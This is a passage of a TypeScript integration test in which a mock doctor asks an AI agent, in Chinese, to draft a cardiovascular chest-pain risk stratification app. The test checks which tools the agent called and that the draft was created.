
    const sendRes = await runtime.app.request(`/api/agents/sessions/${session.session.sessionId}/messages`, {
      method: 'POST',
      headers: mockAgentHeaders(doctorCookie),
      body: JSON.stringify({
        content: '请帮我基于心血管专病数据创建一个胸痛分层分析应用草稿。',
      }),
    })
    expect(sendRes.status).toBe(202)

    const settled = await waitForIdle(runtime, doctorCookie, session.session.sessionId)
    const toolNames = settled.messages
      .flatMap(m => m.blocks)
      .filter((b): b is Extract<typeof b, { type: 'tool-call' }> => b.type === 'tool-call')
      .map(b => b.name)
    expect(toolNames).toContain('read_clinical_playbook')
    expect(toolNames).toContain('app_run_analytical_query')
    expect(toolNames).toContain('app_create_draft')

    // Verify created draft exists in /api/apps/v1/apps
    const appsAfterRes = await runtime.app.request('/api/apps/v1/apps', {
      headers: { cookie: doctorCookie },
    })
    const appsAfter = await appsAfterRes.json() as { apps: Array<{ title: string }> }
    expect(appsAfter.apps.some(a => a.title === 'AI 生成心血管风险分层看板')).toBe(true)
  })
})
